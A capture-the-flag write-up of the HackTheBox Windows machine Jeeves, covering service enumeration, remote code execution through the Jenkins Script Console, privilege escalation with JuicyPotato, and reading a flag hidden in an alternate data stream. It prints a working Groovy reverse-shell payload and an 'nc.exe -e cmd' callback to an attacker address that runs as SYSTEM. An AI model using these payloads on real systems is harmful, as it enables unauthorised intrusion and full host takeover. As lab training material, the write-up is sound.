---
title: "Jeeves HackTheBox Writeup: Jenkins RCE, JuicyPotato and ADS"
description: >-
  Jeeves HackTheBox Medium Windows machine writeup covering Jenkins Script
  Console RCE, Groovy reverse shells, JuicyPotato, SeImpersonatePrivilege, and
  Alternate Data Streams.
icon: windows
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: false
  actions:
    visible: true
  anchors:
    visible: true
---

# Jeeves

{% embed url="https://app.hackthebox.com/machines/114" %}

{% hint style="warning" %}
**Skills**

* Network and web-service enumeration with Nmap and Gobuster.
* Jenkins Script Console remote code execution using Groovy.
* Windows privilege escalation with `SeImpersonatePrivilege` and JuicyPotato.
* NTFS Alternate Data Stream discovery and extraction.
{% endhint %}

### Reconnaissance

#### Prepare the workspace

<figure><img src="../../../.gitbook/assets/image (1526).png" alt=""><figcaption></figcaption></figure>

#### Identify the operating system

The TTL value of `128` indicates a Windows host.

<figure><img src="../../../.gitbook/assets/image (1527).png" alt=""><figcaption></figcaption></figure>

#### Scan for open ports

Run a full TCP SYN scan:

```bash
sudo nmap -p- --open -sS -n -Pn --min-rate 5000 -vvvv 10.129.228.112 -oG allPorts
```

The scan identifies ports `80`, `135`, `445`, and `50000`.

<figure><img src="../../../.gitbook/assets/image (1528).png" alt=""><figcaption></figcaption></figure>

Run targeted service and version detection:

```bash
nmap -sCV -p80,135,445,50000 10.129.228.112 -oN targeted
```

<figure><img src="../../../.gitbook/assets/image (1529).png" alt=""><figcaption></figcaption></figure>

#### Inspect the web service

Port `50000` identifies itself as Jetty:

`Powered by Jetty:// 9.4.z-SNAPSHOT`

<figure><img src="../../../.gitbook/assets/image (1530).png" alt=""><figcaption></figcaption></figure>

Enumerate web paths:

```bash
gobuster dir -w `fzf-wordlists` -u http://10.129.228.112:50000 -t 100
```

<figure><img src="../../../.gitbook/assets/image (1531).png" alt=""><figcaption></figcaption></figure>

The `/askjeeves` path hosts Jenkins `2.87`.

<figure><img src="../../../.gitbook/assets/image (1536).png" alt=""><figcaption></figcaption></figure>

### Initial access

#### Use the Jenkins Script Console

Open the **Script Console** at `/askjeeves/script`. It accepts Groovy code and runs it on the Jenkins host.

<figure><img src="../../../.gitbook/assets/image (1542).png" alt=""><figcaption></figcaption></figure>

Run a harmless command to confirm code execution:

```groovy
def process = "PowerShell.exe cmd.exe /c dir".execute()
println "Found text ${process.text}"
```

The command output confirms remote code execution.

<figure><img src="../../../.gitbook/assets/image (1550).png" alt=""><figcaption></figcaption></figure>

#### Obtain a reverse shell

Start a listener on port `443`:

```bash
sudo rlwrap nc -nvlp 443
```

Run this Groovy payload in the Script Console. Replace the callback address and port as needed.

{% code overflow="wrap" %}
```groovy
Thread.start {
String host="10.10.15.2";
int port=443;
String cmd="cmd.exe";
Process p=new ProcessBuilder(cmd).redirectErrorStream(true).start();Socket s=new Socket(host,port);InputStream pi=p.getInputStream(),pe=p.getErrorStream(), si=s.getInputStream();OutputStream po=p.getOutputStream(),so=s.getOutputStream();while(!s.isClosed()){while(pi.available()>0)so.write(pi.read());while(pe.available()>0)so.write(pe.read());while(si.available()>0)po.write(si.read());so.flush();po.flush();Thread.sleep(50);try {p.exitValue();break;}catch (Exception e){}};p.destroy();s.close();
}
```
{% endcode %}

The listener receives a shell as `kohsuke`.

<figure><img src="../../../.gitbook/assets/image (1572).png" alt=""><figcaption></figcaption></figure>

#### Review Jenkins credentials

The Jenkins configuration contains an encrypted API token:

{% code overflow="wrap" %}
```bash
AQAAABAAAAAwID3cR3pyZaEkaDPU25Z0S+nrU8+gDgB0JEWORJ5L1P2T+zXc/tSs2IVn1ugWLaui54D6yYki4vhXQtGhqUSeFw==
```
{% endcode %}

It also stores the administrator password as a BCrypt hash:

{% code overflow="wrap" %}
```bash
$2a$10$QyIjgAFa7r3x8IMyqkeCluCB7ddvbR7wUn1GmFJNO2jQp2k8roehO
```
{% endcode %}

<figure><img src="../../../.gitbook/assets/image (1575).png" alt=""><figcaption></figcaption></figure>

#### Capture the user flag

{% code overflow="wrap" %}
```bash
type C:\Users\kohsuke\Desktop\user.txt
```
{% endcode %}

<figure><img src="../../../.gitbook/assets/image (1576).png" alt=""><figcaption></figcaption></figure>

### Privilege escalation

#### Transfer the required tools

Host the files from the attacker machine:

{% code overflow="wrap" %}
```bash
smbserver.py share $(pwd) -smb2support
```
{% endcode %}

Copy `nc.exe` and JuicyPotato to the target:

{% code overflow="wrap" %}
```bash
copy \\10.10.15.2\share\nc.exe C:\Users\kohsuke\Downloads\nc.exe
```
{% endcode %}

```bash
copy \\10.10.15.2\share\JuicyPotato.exe C:\Users\kohsuke\Downloads\JuicyPotato.exe
```

<figure><img src="../../../.gitbook/assets/image (1598).png" alt=""><figcaption></figcaption></figure>

#### Exploit `SeImpersonatePrivilege`

Start a listener for the elevated shell:

{% code overflow="wrap" %}
```bash
rlwrap nc -nlvp 4444
```
{% endcode %}

Run JuicyPotato to spawn `nc.exe` as `NT AUTHORITY\SYSTEM`:

{% code overflow="wrap" %}
```bash
.\JuicyPotato.exe -t * -l 1337 -p C:/Windows/System32/cmd.exe -a "/c c:/Users/kohsuke/Downloads/nc.exe -e cmd 10.10.15.2 4444"
```
{% endcode %}

The callback runs as `NT AUTHORITY\SYSTEM`.

<figure><img src="../../../.gitbook/assets/image (1599).png" alt=""><figcaption></figcaption></figure>

### Root flag

List alternate data streams in the Administrator desktop directory:

```cmd
cd C:\Users\Administrator\Desktop
dir /r
```

The output shows the flag in the `hm.txt:root.txt:$DATA` stream. Read it directly:

```bash
more < hm.txt:root.txt:$DATA
```

This completes the machine as `NT AUTHORITY\SYSTEM`.

<figure><img src="../../../.gitbook/assets/image (1606).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/image (1607).png" alt="" width="563"><figcaption></figcaption></figure>
